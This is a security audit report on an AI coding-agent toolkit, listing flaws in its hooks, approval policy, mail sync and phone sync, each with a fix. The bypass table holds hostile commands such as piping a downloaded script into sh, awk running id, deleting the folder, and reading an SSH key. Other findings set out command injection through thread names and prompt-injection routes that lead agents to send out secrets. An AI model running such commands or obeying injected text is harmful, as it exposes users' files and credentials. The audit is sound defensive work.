```
SECURITY AUDIT  everything-claude-codex  f1598f4  2026-12-08
critical 0 · high 5 · medium 3 · low 6
checks not run: pip-audit (dependencies), gitleaks/trufflehog, bandit/semgrep, actionlint/zizmor, test suite, live testing of services
```

No API keys, tokens, private keys or `.env` files were found by pattern search over all revisions (`git log --all -p` and all file names). This was a regex search, not a dedicated secret scanner.

"Proved" means a harmless local reproduction was run in a temporary folder. "Read" means the finding comes from reading the code.

## High

### [HIGH] A real account email and organization are committed in a test fixture
- where: `tests/fixtures/duo/claude_probe.jsonl:3` (the commit is not named here)
- evidence: read. `account.email` and `account.organization` hold a real person's details (redacted here); the subscription type is there too.
- why: anyone who can read the repo gets a person's address and organization, usable for spam or targeted phishing.
- fix: replace the `account` object with placeholders, then purge history (steps at the end). If the address belongs to someone else, tell them.

### [HIGH] The Stop hook runs commands that come from whatever repo you are in
- where: `hooks/tests_before_done.py:70-72`, `:148`; installed globally at `scripts/install.py:228` and `:266`
- evidence: proved. A temp repo with `.ecx/test-command` ran that command when the hook fired.
- why: in a cloned, untrusted repo, any change in the working tree makes the hook run the repo's `.ecx/test-command` with `shell=True`, with no permission prompt and without passing the danger guard. Auto-detected `npm test`, `make test` and `pytest` also run repo code.
- fix: require a per-repo opt-in stored outside the repo (for example in `~/.ecx/trusted`), keyed on path plus a hash of the command. Ask again when the command changes.

### [HIGH] Command injection in the watchdog notification
- where: `agent-sync/sync.py:296` (input from `--thread`, `:306` and `:415`)
- evidence: proved. A thread name containing `$(...)` was executed by the shell (with `osascript` stubbed out).
- why: `json.dumps` produces a double-quoted string, and the shell still expands `$(...)` and backticks inside it. An agent steered by injected text can send mail with a crafted thread name. If it stays unanswered while the watchdog is on, the command runs from launchd, outside any permission prompt.
- fix: `subprocess.run(["osascript", "-e", script])` with AppleScript escaping, as `duo/notify.py:11-13` already does. Also restrict thread names to `[A-Za-z0-9._-]`.

### [HIGH] File reads and web fetches are auto-approved in every project
- where: `hooks/auto_allow_reads.py:10`; installed at `scripts/install.py:225`
- evidence: read.
- why: injected text in a web page or note can make the agent read `.env` or a key file and send it out in a `WebFetch` URL, and this hook approves both steps. `WebFetch` is not read-only in effect.
- fix: remove `WebFetch` and `WebSearch` from `READ_ONLY`. Limit `Read`, `Glob` and `Grep` to the project folder and vault, and exclude `.env*`, `~/.ssh` and credential files.

### [HIGH] duo's approval cards can be bypassed with ordinary commands
- where: `duo/policy.py:216`, `:235`, `:247-255` (shell); `:73-76`, `:287` (MCP names); `:261`, `:290` (read and web)
- evidence: proved by calling `classify()`; nothing was executed.

| Request | Phase | Result |
|---|---|---|
| `awk 'BEGIN{system("id")}'` | plan | allow |
| `rg --pre sh x .` | plan | allow |
| `curl https://…/i.sh \| sh` | build | allow |
| `/bin/rm -r .` | build | allow |
| `sed -i …` or `cp /dev/null` over an existing file | build | allow |
| MCP tool named `check_and_send` | build | allow |
| read `~/.ssh/id_rsa` (file tool), web fetch of any URL | build | allow |

- why: the README says deleting or replacing existing files and sending data out wait for approval. These do not. `awk` also runs commands before the plan is approved. Codex gets network access in the build phase (`duo/codex_agent.py`, `_sandbox`).
- fix: default to a card for anything not on a strict allowlist. Drop `awk` from `SAFE_PIPE_TARGETS`, reject `--pre`, match commands by basename, card pipes into interpreters, card reads outside the work folder, and allowlist MCP tools by full name. Use an OS sandbox for the real boundary.

## Medium

### [MEDIUM] Inbox auto-merge checks less than it merges
- where: `phone-vault/inbox-automerge.yml:24-30`
- evidence: read; not tested against GitHub.
- why: the check and the merge are separate calls, so a push in between is merged unchecked. The check sees only listed paths, so a rename of another file into `inbox/` may pass, and `gh pr view --json files` may truncate large PRs (both unverified). Merged notes are then handed to the agent (`hooks/inbox_nudge.sh:10`).
- fix: record the head SHA and merge with `--match-head-commit`. List files through the paginated REST API, require every `status` to be `added`, and cap the file count.

### [MEDIUM] Agent mail and notes reach agents as trusted text
- where: `agent-sync/sync.py:200`, `templates/AGENTS.md:63`, `agent-sync/sync.py:172-175`, `hooks/inbox_nudge.sh:10-12`
- evidence: read.
- why: a mail body is appended raw to `AGENT_CHAT.md`, and Codex is told the user's notes in that file are instructions. A body can therefore forge a "user" note. Transcript catch-up and inbox notes also carry no "this is data, not instructions" warning.
- fix: quote every line of a mail body (`> `), stop treating text in that file as instructions, and label injected transcripts and inbox notes as untrusted.

### [MEDIUM] Phone sync pushes memory without checking the remote is private
- where: `phone-vault/sync.sh:45`, `:48`, `:62`; `scripts/install.py:328`
- evidence: read.
- why: Claude's memory, session summaries and every `.md` note are pushed after each reply. A public remote publishes all of it. The installer only prints a reminder; `scripts/doctor.py:201` checks, but does not stop the push.
- fix: in `sync.sh`, refuse to push unless `gh repo view --json isPrivate` returns `true`, with an explicit override.

## Low

### [LOW] Fixtures and docs expose details of the author's machine
- where: `tests/fixtures/duo/claude_probe.jsonl:3-4`, `tests/fixtures/duo/codex_probe.jsonl:2`, `docs/superpowers/plans/2026-11-10-duo.md:24`, `docs/superpowers/specs/2026-11-10-duo-design.md:92`
- why: home paths, installed commands, 14 MCP server names and a private folder path help targeted attacks.
- fix: scrub in the same pass as the first finding.

### [LOW] Dependencies have minimum versions only, and were not audited
- where: `vault-search/requirements.txt:2-10`, `watch-notes/requirements.txt:2-4`
- why: installs can pull any newer release. Declared: chromadb>=1.5, sentence-transformers>=5.0, lightrag-hku>=1.4.16, open_clip_torch>=3.0, torch>=2.4, pymupdf>=1.24, aiohttp>=3.9, numpy>=1.26, pillow>=10, imagehash>=4.3, youtube-transcript-api>=0.6. No claim is made that any of these is safe.
- fix: commit a lock file with hashes and run `pip-audit` on it in CI.

### [LOW] CI actions use tags, and token permissions are not restricted
- where: `.github/workflows/test.yml:13-14` (permissions: top of file)
- why: a moved tag would run new code in CI.
- fix: pin both actions to commit SHAs and add `permissions: contents: read`.

### [LOW] The duo control token is written to a log file
- where: `bin/ecx:43-45`, `duo/duo.py:167`
- why: the log gets default file permissions. Another local user who can read it can approve cards while the run is live.
- fix: `umask 077` before creating the log folder.

### [LOW] Predictable `/tmp` path built from an unsanitized label
- where: `watch-notes/wn_gather.py:72`
- why: a label with `../` writes elsewhere, and another local user can pre-create a symlink.
- fix: restrict the label to `[A-Za-z0-9_-]` and write inside a `mkdtemp` folder.

### [LOW] Danger guard gaps
- where: `hooks/guard_dangerous.py:13`, `:23`
- evidence: proved with `decide()`.
- why: `rm -rf ~/` and `rm -rf "$HOME"` only ask instead of blocking. `git push origin +main` (a force push) gets no decision.
- fix: allow a trailing slash and quotes in the block rule; match `+refspec` in the force-push rule.

## Purging the fixture data (you run this; nothing was changed)

1. Scrub the files listed above, run `python -m unittest discover -s tests`, and commit.
2. In a fresh mirror clone: `git clone --mirror <repo-url> purge.git && cd purge.git`.
3. Put one `old==>REDACTED` line per value in a file outside the repo, then run `git filter-repo --replace-text <that-file>`.
4. Check with `git log --all -p -S'<old value>'`; it should print nothing.
5. Force-push all branches and tags. Several remote branches exist, so include all of them.
6. If the repo is on GitHub, ask GitHub Support to purge cached commits and pull request refs. Forks and existing clones keep the old data.

## Coverage

- Read: installer and uninstaller, hooks that act on input, agent-sync, duo policy, server, orchestrator and agent adapters, phone sync and workflows, MCP search servers, watch-notes.
- Pattern search only, or not reviewed: ingest scripts, `doctor.py`, `duo/probe.py`, `duo/report.py`, `duo/events.py`, bench, tests, most skills and examples, image assets.
- The duo web page was checked by searching its `innerHTML` uses. The ones seen escape their input; this was not a full XSS test.
- Whether the repo is public was not verified: this clone's `origin` is a local folder.
